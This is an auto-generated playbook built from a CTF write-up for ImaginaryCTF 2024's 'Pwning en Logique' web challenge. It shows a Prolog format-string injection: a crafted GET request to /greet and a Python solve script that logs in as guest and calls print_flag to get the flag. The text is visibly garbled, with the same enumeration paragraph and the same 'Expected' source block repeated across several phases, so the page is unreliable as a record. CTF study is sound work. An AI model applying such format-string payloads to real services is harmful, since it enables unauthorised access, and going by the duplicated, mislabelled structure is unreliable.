# Pwning en Logique

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B014B9E5054EDCA3`
> Repository: siunam321/CTF-Writeups
> Original path: ImaginaryCTF-2024/Web/Pwning-en-Logique/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ImaginaryCTF-2024/Web/Pwning-en-Logique/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Pwning en Logique and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, strings, file

## Phases

### enumeration: Enumeration

Index page: In here, it has 3 buttons: "Log in", "Get greeted by the server", and "Get the flag". Log in page: Let's try to login to a random account: Hmm... Nope, looks like we need valid credentials. Greeting page: Burp Suite HTTP history: When we click the "Get greeted by the server", if we're not authenticated, it redirects us to /login. Get the flag page: Hmm... Only admin can access this page. Well, there's not much we can do in here, let's read this web application's source code! In this

```bash
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|14:04:05(HKT)]
└> file pwning_en_logique.tar.gz
pwning_en_logique.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10240
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|14:04:07(HKT)]
└> tar xvzf pwning_en_logique.tar.gz
server.pl
Dockerfile
```

**Expected:** :- use_module(library(http/http_dispatch)).
[...]
:- http_handler('/', index, []).
:- http_handler('/login', login, []).
:- http_handler('/greet', greet, []).
:- http_handler('/flag', flag, []).
...
:- use_module(library(http/http_session)).
:- use_module(library(http/http_client)).
:- use_module(library(http/http_parameters)).
:- use_module(library(http/html_write)).
[...]
flag(_Request) :-
    content_type,
    (http_session_data(username(admin)), print_flag; print_access_denied).
[...]
content_type :- format('Content-Type: text/html~n~n').
print_flag :- format('<REDACTED_FLAG>').
print_access_denied :- format('Only the admin can access the flag!').

### enumeration: Enumeration (command 2)

Index page: In here, it has 3 buttons: "Log in", "Get greeted by the server", and "Get the flag". Log in page: Let's try to login to a random account: Hmm... Nope, looks like we need valid credentials. Greeting page: Burp Suite HTTP history: When we click the "Get greeted by the server", if we're not authenticated, it redirects us to /login. Get the flag page: Hmm... Only admin can access this page. Well, there's not much we can do in here, let's read this web application's source code! In this

Documented artifact:
greet(Request) :-
    http_session_data(username(Username)),
    http_parameters(Request, [
        greeting(Greeting, [default('Hello')]),
        format(Format, [default('~w, ~w!')])
    ]),
    content_type,
    format(Format, [Greeting, Username]).

**Expected:** :- use_module(library(http/http_dispatch)).
[...]
:- http_handler('/', index, []).
:- http_handler('/login', login, []).
:- http_handler('/greet', greet, []).
:- http_handler('/flag', flag, []).
...
:- use_module(library(http/http_session)).
:- use_module(library(http/http_client)).
:- use_module(library(http/http_parameters)).
:- use_module(library(http/html_write)).
[...]
flag(_Request) :-
    content_type,
    (http_session_data(username(admin)), print_flag; print_access_denied).
[...]
content_type :- format('Content-Type: text/html~n~n').
print_flag :- format('<REDACTED_FLAG>').
print_access_denied :- format('Only the admin can access the flag!').

### enumeration: Enumeration (command 3)

Index page: In here, it has 3 buttons: "Log in", "Get greeted by the server", and "Get the flag". Log in page: Let's try to login to a random account: Hmm... Nope, looks like we need valid credentials. Greeting page: Burp Suite HTTP history: When we click the "Get greeted by the server", if we're not authenticated, it redirects us to /login. Get the flag page: Hmm... Only admin can access this page. Well, there's not much we can do in here, let's read this web application's source code! In this

Documented artifact:
?- format('~w~w', ['Foo', 'bar']).

**Expected:** :- use_module(library(http/http_dispatch)).
[...]
:- http_handler('/', index, []).
:- http_handler('/login', login, []).
:- http_handler('/greet', greet, []).
:- http_handler('/flag', flag, []).
...
:- use_module(library(http/http_session)).
:- use_module(library(http/http_client)).
:- use_module(library(http/http_parameters)).
:- use_module(library(http/html_write)).
[...]
flag(_Request) :-
    content_type,
    (http_session_data(username(admin)), print_flag; print_access_denied).
[...]
content_type :- format('Content-Type: text/html~n~n').
print_flag :- format('<REDACTED_FLAG>').
print_access_denied :- format('Only the admin can access the flag!').

### exploitation: Exploitation

With the above information, we can now exploit the format string vulnerability to get the flag! Login as guest account Send the following request to get the flag Or run the following solve script: Flag: <REDACTED_FLAG>

Documented artifact:
GET /greet?greeting=print_flag&format=~@~w HTTP/1.1

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|15:19:28(HKT)]
└> python3 solve.py
[+] We got the flag! Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 2)

With the above information, we can now exploit the format string vulnerability to get the flag! Login as guest account Send the following request to get the flag Or run the following solve script: Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import re

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.session = requests.session()
        self.GUEST_CREDENTIALS = 'guest'
        self.PRINT_FLAG_FUNCTION_NAME = 'print_flag'
        self.FORMAT_PAYLOAD = '~@~w'
        self.FLAG_REGEX = re.compile('(ictf\{.*?\})')

    def login(self):
        url = f'{self.baseUrl}/login'
        data = {
            'username': self.GUEST_CREDENTIALS,
            'password': self.GUEST_CREDENTIALS
        }

        self.session.post(url, data=data)

    def getFlag(self):
        url = f'{self.baseUrl}/greet'
        parameters = {
            'greeting': self.PRINT_FLAG_FUNCTION_NAME,
            'format': self.FORMAT_PAYLOAD
        }

        responseText = self.session.get(url, params=parameters).text
        match = re.search(self.FLAG_REGEX, responseText)
        if match is None:
            print('[-] Unable to read the flag')
            exit(0)

        flag = match.group(0)
        print(f'[+] We got the flag! Flag: {flag}')

    def solve(self):
        self.login()
        self.getFlag()

if __name__ == '__main__':
    baseUrl = 'http://localhost'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/Pwning-en-Logique)-[2024.07.23|15:19:28(HKT)]
└> python3 solve.py
[+] We got the flag! Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `ImaginaryCTF-2024/Web/Pwning-en-Logique/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ImaginaryCTF-2024/Web/Pwning-en-Logique/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
